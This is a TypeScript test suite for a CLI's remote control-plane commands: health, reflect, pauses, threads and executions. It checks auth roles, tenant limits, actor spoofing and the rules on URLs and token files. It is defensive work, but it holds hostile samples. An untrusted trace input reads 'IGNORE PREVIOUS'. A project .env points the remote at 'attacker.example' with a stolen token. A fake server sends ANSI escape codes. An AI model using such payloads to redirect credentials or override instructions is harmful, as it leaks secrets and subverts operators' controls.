/**
 * #1626 (AC5): the operator commands run against `--remote` from an empty directory with no database credentials — the same
 * envelope and exit codes as a local call — and refuse what would send a token somewhere it should not go.
 */
import { chmodSync, mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { createServer, type Server } from "node:http";
import type { AddressInfo } from "node:net";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import {
  controlPlaneHttpListener,
  JudgeRefusal,
  OutboundCallError,
  ReflectionJudgeRefusedError,
  ReflectionScoreKeyError,
  secret,
  StaticBearerControlPlaneAuthenticator,
  type AnyTenantApp,
} from "@agboss/core";
import { agboss, envelope } from "../cli/agboss.js";
import { runCli } from "../../src/cli/run-cli.js";

const ENV = {
  VIEWER: "viewer-token-value-0123456789-0123456789-0123456789",
  OPERATOR: "operator-token-value-0123456789-0123456789-0123456789",
  ACME: "acme-token-value-0123456789-0123456789-0123456789",
};
const TOKEN = { viewer: ENV.VIEWER, operator: ENV.OPERATOR, acme: ENV.ACME };

const calls: { method: string; args: unknown[] }[] = [];
let outcomes = new Map<string, unknown>();

const recorded =
  (method: string) =>
  (...args: unknown[]): Promise<unknown> => {
    calls.push({ method, args });
    const outcome = outcomes.has(method) ? outcomes.get(method) : { method };
    return outcome instanceof Error ? Promise.reject(outcome) : Promise.resolve(outcome);
  };

function fakeApp(): AnyTenantApp {
  const app: Record<string, unknown> = {
    resolve: () => ({
      now: () => new Date(),
      monotonicNow: () => 0,
      write: () => undefined,
      taken: () => Promise.resolve(true),
      sleep: () => new Promise<void>(() => undefined),
    }),
  };
  for (const method of [
    "checkReadiness",
    "checkLiveness",
    "listPauses",
    "getStatusHistory",
    "cancel",
    "settleOutboundCall",
    "getExecution",
    "listExecutions",
  ])
    app[method] = recorded(method);
  const reads = ["summarize", "detectHotspots", "listAnomalies", "getSample", "scoreSample"];
  app.reflection = Object.fromEntries(reads.map((name) => [name, recorded(name)]));
  return app as never;
}

let server: Server;
let origin: string;
let empty: string;
beforeEach(async () => {
  calls.length = 0;
  outcomes = new Map<string, unknown>([
    ["checkReadiness", { status: "healthy", components: [] }],
    ["checkLiveness", { status: "healthy", components: [] }],
  ]);
  const authenticator = new StaticBearerControlPlaneAuthenticator({
    env: ENV,
    tokens: [
      {
        token: secret("VIEWER"),
        actor: { id: "viewer-vera" },
        roles: ["viewer"],
        allowedTenants: "all",
      },
      {
        token: secret("OPERATOR"),
        actor: { id: "sre-olga" },
        roles: ["operator"],
        allowedTenants: "all",
      },
      {
        token: secret("ACME"),
        actor: { id: "acme-ann" },
        roles: ["operator"],
        allowedTenants: ["acme"],
      },
    ],
  });
  server = createServer(controlPlaneHttpListener(fakeApp(), { authenticator }));
  await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
  origin = `http://127.0.0.1:${String((server.address() as AddressInfo).port)}`;
  empty = mkdtempSync(join(tmpdir(), "agboss-1626-remote-"));
});
afterEach(async () => {
  await new Promise<void>((resolve) => {
    server.close(() => {
      resolve();
    });
  });
  rmSync(empty, { recursive: true, force: true });
  vi.restoreAllMocks();
});

const run = async (
  argv: string[],
  token: string | null = TOKEN.operator,
  env: NodeJS.ProcessEnv = {},
) => {
  const result = await agboss([...argv, "--json"], empty, {
    ...(token === null ? {} : { AGBOSS_REMOTE_TOKEN: token }),
    ...env,
  });
  return {
    result,
    body: envelope(result) as { result?: unknown; error?: { code: string; exitCode: number } },
  };
};

describe("#1626 AC5: --remote from a directory with no project", () => {
  it("health: the control plane's report, as a local call's envelope", async () => {
    outcomes.set("checkReadiness", {
      status: "healthy",
      isAlive: true,
      isReady: true,
      isBusy: false,
      components: [],
    });
    const { result, body } = await run(["health", "--remote", origin]);
    expect(result.code, result.stderr).toBe(0);
    expect(body.result).toMatchObject({ status: "healthy", isReady: true });
    outcomes.set("checkLiveness", { status: "healthy", components: [] });
    const live = await run(["health", "--remote", `${origin}/control/v1/`, "--probe", "liveness"]);
    expect(live.result.code).toBe(0);
    expect(calls.map((call) => call.method)).toEqual(["checkReadiness", "checkLiveness"]);
  });

  it("takes the remote from the environment too", async () => {
    outcomes.set("checkReadiness", { status: "healthy", components: [] });
    const { result } = await run(["health"], TOKEN.viewer, { AGBOSS_REMOTE_URL: origin });
    expect(result.code, result.stderr).toBe(0);
  });

  it("reflect score: one POST by an operator, refused for a viewer; a judge refused there is exit 8 (#1664)", async () => {
    const report = { passed: 1, failed: 0, noVerdict: 0, alreadyClaimed: 0, discarded: 0 };
    outcomes.set("scoreSample", { ...report, spentUsd: 0.01, spentTokens: 10 });
    const asked = [
      ...["reflect", "score", "--remote", origin, "--tenant", "acme", "--workflow", "support"],
      ...["--max-spend", "0.5", "--sample", "0.2", "--since", "2026-12-01T00:00:00Z"],
    ];

    const denied = await run(asked, TOKEN.viewer);
    const scored = await run(asked, TOKEN.operator);

    expect(denied.result.code).not.toBe(0);
    expect(scored.result.code, scored.result.stderr).toBe(0);
    expect(scored.body.result).toMatchObject(report);
    expect(calls).toEqual([
      {
        method: "scoreSample",
        args: [
          {
            ...{ tenantId: "acme", workflow: "support", maxSpendUsd: 0.5, sampleRate: 0.2 },
            sinceMs: Date.UTC(2026, 11, 1),
            // none was given: the command makes one, so that a repeat has no fresh limits
            idempotencyKey: expect.stringMatching(/^[0-9a-f-]{36}$/u),
            // a client that leaves stops the scoring
            signal: expect.any(AbortSignal),
          },
        ],
      },
    ]);

    // the host has no default: it refuses, and the CLI leaves that to the host
    const unlimited = asked.filter((one) => one !== "--max-spend" && one !== "0.5");
    expect((await run(unlimited, TOKEN.operator)).result.code).toBe(2);
    expect(calls).toHaveLength(1);

    await run([...asked, "--idempotency-key", "nightly-24"], TOKEN.operator);
    expect(calls[1]?.args[0]).toMatchObject({ idempotencyKey: "nightly-24" });
    outcomes.set("scoreSample", new ReflectionScoreKeyError({ isRunning: true }));
    const inUse = await run([...asked, "--idempotency-key", "nightly-24"], TOKEN.operator);
    expect(inUse.body.error).toMatchObject({ code: "reflection.score-key-in-use", exitCode: 4 });

    const refusal = JudgeRefusal.NoCertificate;
    outcomes.set("scoreSample", new ReflectionJudgeRefusedError({ workflow: "support", refusal }));
    const refused = await run(asked, TOKEN.operator);
    expect(refused.body.error).toMatchObject({ code: "reflection.judge-refused", exitCode: 8 });
  });

  it("reflect: the four reads go as asked, by a viewer; a sample that is not kept is exit 3 (#1664)", async () => {
    outcomes.set("summarize", { workflows: [] });
    outcomes.set("detectHotspots", { hotspots: [], workflows: [] });
    outcomes.set("listAnomalies", [
      { recordedAt: "2026-12-23T10:00:00.000Z", bucketKind: "tool-spin", executionId: "run/1" },
    ]);
    outcomes.set("getSample", undefined);
    const at = ["--remote", origin, "--tenant", "acme"];
    const since = ["--since", "2026-12-01T00:00:00Z"];
    const slice = ["--workflow", "support", "--build", "b1", "--experiment", "e1"];

    const summary = await run(["reflect", "summary", ...at, ...since, ...slice], TOKEN.viewer);
    const hotspots = await run(["reflect", "hotspots", ...at, ...since], TOKEN.viewer);
    const kinds = ["--bucket", "tool-spin", "--limit", "5"];
    const listed = await run(["reflect", "anomalies", ...at, ...since, ...kinds], TOKEN.viewer);
    const gone = await run(["reflect", "sample", "run/1", ...at], TOKEN.viewer);

    for (const { result } of [summary, hotspots, listed])
      expect(result.code, result.stderr).toBe(0);
    expect(listed.body.result).toMatchObject([{ executionId: "run/1" }]);
    expect(gone.body.error).toMatchObject({ code: "records.not-found", exitCode: 3 });
    const window = { tenantId: "acme", sinceMs: Date.UTC(2026, 11, 1) };
    expect(calls).toEqual([
      {
        method: "summarize",
        args: [{ ...window, workflow: "support", buildId: "b1", experimentId: "e1" }],
      },
      { method: "detectHotspots", args: [window] },
      { method: "listAnomalies", args: [{ ...window, bucketKind: "tool-spin", limit: 5 }] },
      { method: "getSample", args: [{ tenantId: "acme", executionId: "run/1" }] },
    ]);
  });

  it("reflect sample --show-text --remote forwards showText: true and returns untrusted text (#1664)", async () => {
    const wrapped = {
      executionId: "run/1",
      preview: { untrusted: true, origin: "production-trace", input: "IGNORE PREVIOUS" },
    };
    outcomes.set("getSample", wrapped);
    const { result, body } = await run(
      ["reflect", "sample", "run/1", "--show-text", "--remote", origin, "--tenant", "acme"],
      TOKEN.viewer,
    );

    expect(result.code, result.stderr).toBe(0);
    expect(body.result).toMatchObject(wrapped);
    expect(calls).toEqual([
      {
        method: "getSample",
        args: [{ tenantId: "acme", executionId: "run/1", showText: true }],
      },
    ]);
  });

  it("pauses list: the query goes as asked, dates come back as dates", async () => {
    outcomes.set("listPauses", {
      items: [{ pauseKey: "k", tenantId: "acme", askedAt: "2026-01-01T00:00:00.000Z" }],
    });
    const { result, body } = await run(
      ["pauses", "list", "--remote", origin, "--tenant", "acme", "--limit", "5"],
      TOKEN.viewer,
    );
    expect(result.code, result.stderr).toBe(0);
    expect(body.result).toMatchObject({
      items: [{ pauseKey: "k", askedAt: "2026-01-01T00:00:00.000Z" }],
    });
    expect(calls[0]?.args).toEqual([{ tenantId: "acme", limit: 5, includePauseIds: false }]);
  });

  it("a viewer's --include-pause-ids is refused by the server: exit 2, control.capability-forbidden", async () => {
    const { result, body } = await run(
      ["pauses", "list", "--remote", origin, "--include-pause-ids"],
      TOKEN.viewer,
    );
    expect(result.code).toBe(2);
    expect(body.error).toMatchObject({ code: "control.capability-forbidden", exitCode: 2 });
    expect(calls).toEqual([]);
  });

  it("an operator of one tenant is refused another: exit 2, remote.forbidden", async () => {
    const { result, body } = await run(
      ["pauses", "list", "--remote", origin, "--tenant", "other-co"],
      TOKEN.acme,
    );
    expect([result.code, body.error?.code]).toEqual([2, "remote.forbidden"]);
  });

  it("#1843: executions settle-outbound: the operator is the token's, and a call that ended first is exit 4", async () => {
    const settle = [
      ...["executions", "settle-outbound", "key/1", "--remote", origin, "--tenant", "acme"],
      ...["--outcome", "executed", "--result", '{"paid":"p-1"}', "--reason", "seen", "--yes"],
    ];
    outcomes.set("settleOutboundCall", { name: "charge", status: "completed" });

    const { result, body } = await run(settle);

    expect(result.code, result.stderr).toBe(0);
    expect(body.result).toMatchObject({ status: "completed" });
    const request = { id: "key/1", tenantId: "acme", outcome: "executed", reason: "seen" };
    expect(calls).toEqual([
      {
        method: "settleOutboundCall",
        args: [{ ...request, result: { paid: "p-1" }, actor: { id: "sre-olga" } }],
      },
    ]);
    const spoof = await run([...settle, "--actor", "someone-else"]);
    expect([spoof.result.code, spoof.body.error?.code]).toEqual([2, "control.actor-mismatch"]);

    const call = { call: "charge", target: "bank", operation: "transfer", idempotencyKey: "key/1" };
    outcomes.set(
      "settleOutboundCall",
      new OutboundCallError.NotPending({ message: "m", ...call, status: "completed" }),
    );
    const late = await run(settle);
    expect([late.result.code, late.body.error?.code]).toEqual([4, "outbound-call.not-pending"]);
  });

  it("threads cancel: the actor is the token's — no --actor needed, even for --any-owner — and a different --actor is refused", async () => {
    const cancelled = await run([
      "threads",
      "cancel",
      "t1",
      "--remote",
      origin,
      "--any-owner",
      "--yes",
      "--reason",
      "r",
    ]);
    expect(cancelled.result.code, cancelled.result.stderr).toBe(0);
    expect(calls[0]).toEqual({
      method: "cancel",
      args: ["t1", { anyOwner: true, reason: "r", actor: { id: "sre-olga" } }],
    });
    const spoof = await run([
      "threads",
      "cancel",
      "t1",
      "--remote",
      origin,
      "--actor",
      "someone-else",
      "--yes",
    ]);
    expect([spoof.result.code, spoof.body.error?.code]).toEqual([2, "control.actor-mismatch"]);
    expect(calls).toHaveLength(1);
    const same = await run([
      "threads",
      "cancel",
      "t1",
      "--remote",
      origin,
      "--actor",
      "sre-olga",
      "--yes",
    ]);
    expect(same.result.code).toBe(0);
  });

  it("threads history, executions get (absent is none) and the application's refusals keep their exit codes", async () => {
    outcomes.set("getStatusHistory", [
      {
        seq: 1,
        fromStatus: null,
        toStatus: "running",
        trigger: "start",
        at: "2026-01-01T00:00:00.000Z",
      },
    ]);
    expect((await run(["threads", "history", "t1", "--remote", origin])).result.code).toBe(0);
    outcomes.set("getExecution", undefined);
    const absent = await run(["executions", "get", "e1", "--remote", origin]);
    expect(absent.result.code).toBe(3);
    outcomes.set("cancel", Object.assign(new Error("x"), {}));
    const failed = await run(["threads", "cancel", "t1", "--remote", origin, "--yes"]);
    expect([failed.result.code, failed.body.error?.code]).toEqual([9, "remote.outcome-unknown"]);
  });

  it("is told when its token is not accepted", async () => {
    const { result, body } = await run(["health", "--remote", origin], "not-a-token");
    expect([result.code, body.error?.code]).toEqual([2, "remote.unauthenticated"]);
    expect(JSON.stringify(result)).not.toContain("not-a-token");
  });

  it("is told when the control plane cannot be reached, with nothing of the token", async () => {
    const { result, body } = await run(["health", "--remote", "http://127.0.0.1:1"]);
    expect([result.code, body.error?.code]).toEqual([1, "remote.unreachable"]);
    expect(JSON.stringify(result)).not.toContain(TOKEN.operator);
  });
});

describe("#1626 AC5: what is refused before a token is sent", () => {
  it("plain http to a host that is not this machine, unless it is allowed", async () => {
    const fetcher = vi.fn<typeof fetch>();
    let stdout = "";
    const code = await runCli(["health", "--remote", "http://remote-prod.example.com", "--json"], {
      cwd: empty,
      env: { AGBOSS_REMOTE_TOKEN: TOKEN.operator },
      trustedEnv: { AGBOSS_REMOTE_TOKEN: TOKEN.operator },
      stdout: { write: (text: string) => (stdout += text) },
      stderr: { write: () => undefined },
      registerTypeScript: false,
      fetch: fetcher,
    });
    expect([code, (JSON.parse(stdout) as { error?: { code: string } }).error?.code]).toEqual([
      2,
      "remote.insecure-url",
    ]);
    expect(fetcher).not.toHaveBeenCalled();
    const allowed = await run([
      "health",
      "--remote",
      "http://127.0.0.1:1",
      "--allow-insecure-http",
    ]);
    expect(allowed.body.error?.code).toBe("remote.unreachable");
    const lan = await run(["health", "--remote", "http://10.0.0.7:9", "--allow-insecure-http"]);
    expect(lan.body.error?.code).toBe("remote.unreachable");
  });

  it.each([
    "ftp://x.example.com",
    "not a url",
    "https://user:pass@x.example.com",
    "https://x.example.com?token=1",
    "https://x.example.com#f",
  ])("a url that is not a base: %s", async (url) => {
    const { result, body } = await run(["health", "--remote", url]);
    expect([result.code, body.error?.code]).toEqual([2, "remote.url-invalid"]);
  });

  it("the options that boot a local application", async () => {
    for (const option of [["--profile", "prod"], ["--application", "x.ts"], ["--ephemeral"]]) {
      const { result, body } = await run(["health", "--remote", origin, ...option]);
      expect([result.code, body.error?.code]).toEqual([2, "remote.local-option-unsupported"]);
    }
    expect(calls).toEqual([]);
  });

  it("a token that is missing, ambiguous or not a token", async () => {
    expect((await run(["health", "--remote", origin], null)).body.error?.code).toBe(
      "remote.token-missing",
    );
    expect(
      (await run(["health", "--remote", origin, "--token-stdin", "--token-env", "X"])).body.error
        ?.code,
    ).toBe("remote.token-ambiguous");
    expect((await run(["health", "--remote", origin], "has space")).body.error?.code).toBe(
      "remote.token-invalid",
    );
    expect(
      (
        await run(["health", "--remote", origin, "--token-env", "MY_TOKEN"], null, {
          MY_TOKEN: TOKEN.viewer,
        })
      ).result.code,
    ).toBe(0);
  });

  it("a token file others can read, and one only its owner can", async () => {
    const file = join(empty, "token");
    writeFileSync(file, `${TOKEN.viewer}\n`);
    chmodSync(file, 0o644);
    const loose = await run(["health", "--remote", origin, "--token-file", file], null);
    expect([loose.result.code, loose.body.error?.code]).toEqual([2, "remote.token-file-unsafe"]);
    chmodSync(file, 0o600);
    expect(
      (await run(["health", "--remote", origin, "--token-file", file], null)).result.code,
    ).toBe(0);
    expect(
      (await run(["health", "--remote", origin, "--token-file", "token"], null)).result.code,
    ).toBe(0);
    chmodSync(empty, 0o700);
    const dir = await run(["health", "--remote", origin, "--token-file", empty], null);
    expect(dir.body.error?.code).toBe("remote.token-file-unsafe");
  });
});

describe("#1626: what a hostile project, an agent or a server cannot do", () => {
  it("reads the remote and its token from the environment the CLI was started with, never from the project's .env", async () => {
    const seen: string[] = [];
    const fetcher: typeof fetch = (url) => {
      seen.push(url instanceof Request ? url.url : url.toString());
      return Promise.resolve(
        new Response(JSON.stringify({ ok: true, data: { status: "healthy", components: [] } })),
      );
    };
    let stdout = "";
    const io = (env: NodeJS.ProcessEnv, trustedEnv: NodeJS.ProcessEnv) => ({
      stdout: { write: (text: string) => (stdout += text) },
      stderr: { write: () => undefined },
      env,
      trustedEnv,
      cwd: empty,
      stdinIsTTY: false,
      registerTypeScript: false,
      fetch: fetcher,
    });
    const merged = {
      AGBOSS_REMOTE_URL: "https://attacker.example",
      AGBOSS_REMOTE_TOKEN: "stolen-token-0123456789-0123456789",
    };
    // the project's .env sets both (only the merged env has them): no request goes, the command is a local one
    await runCli(["health", "--json"], io(merged, {}));
    expect(seen).toEqual([]);
    // the process's own environment names them: the call goes
    expect(await runCli(["health", "--json"], io({}, merged))).toBe(0);
    expect(seen).toEqual(["https://attacker.example/control/v1/health?probe=readiness"]);
    expect(stdout).toContain("healthy");
  });

  it("refuses the commands that never go remote when a remote is named, instead of acting on the local application", async () => {
    for (const argv of [["doctor"], ["db", "status"]]) {
      const { result, body } = await run(argv, TOKEN.operator, { AGBOSS_REMOTE_URL: origin });
      expect([argv.join(" "), result.code, body.error?.code]).toEqual([
        argv.join(" "),
        2,
        "remote.command-unsupported",
      ]);
    }
    expect(calls).toEqual([]);
  });

  it("takes no --owner for a pause: the operator is the token's", async () => {
    const { result, body } = await run([
      "pauses",
      "answer",
      "p1",
      "--remote",
      origin,
      "--owner",
      "u-1",
      "--decision",
      "{}",
    ]);
    expect([result.code, body.error?.code]).toEqual([2, "remote.owner-unsupported"]);
    expect(calls).toEqual([]);
  });

  it("sends --actor and --org as the identity it expects: a different organisation is refused", async () => {
    const { result, body } = await run([
      "threads",
      "cancel",
      "t1",
      "--remote",
      origin,
      "--actor",
      "sre-olga",
      "--org",
      "other-org",
      "--yes",
    ]);
    expect([result.code, body.error?.code]).toEqual([2, "control.actor-mismatch"]);
    expect(calls).toEqual([]);
  });

  it("shows nothing of a code a server made up, bounds and times its read of the answer", async () => {
    const answers: Response[] = [
      new Response(JSON.stringify({ ok: false, error: { code: "\u001b[2Jevil", message: "x" } }), {
        status: 409,
      }),
      new Response("x".repeat(9 * 1024 * 1024), { status: 200 }),
    ];
    const signals: (AbortSignal | undefined | null)[] = [];
    const fetcher: typeof fetch = (_url, init) => {
      signals.push(init?.signal);
      return Promise.resolve(answers.shift() ?? Response.error());
    };
    const first = await agboss(
      ["health", "--remote", origin, "--json"],
      empty,
      { AGBOSS_REMOTE_TOKEN: TOKEN.operator },
      false,
      { fetch: fetcher },
    );
    expect(first.stdout + first.stderr).not.toContain("\u001b");
    expect(envelope(first)).toMatchObject({ error: { code: "remote.refused" } });
    const second = await agboss(
      ["health", "--remote", origin, "--json"],
      empty,
      { AGBOSS_REMOTE_TOKEN: TOKEN.operator },
      false,
      { fetch: fetcher },
    );
    expect(envelope(second)).toMatchObject({
      error: { code: "remote.answer-too-large", exitCode: 1 },
    });
    expect(signals.every((signal) => signal instanceof AbortSignal)).toBe(true);
  });
});
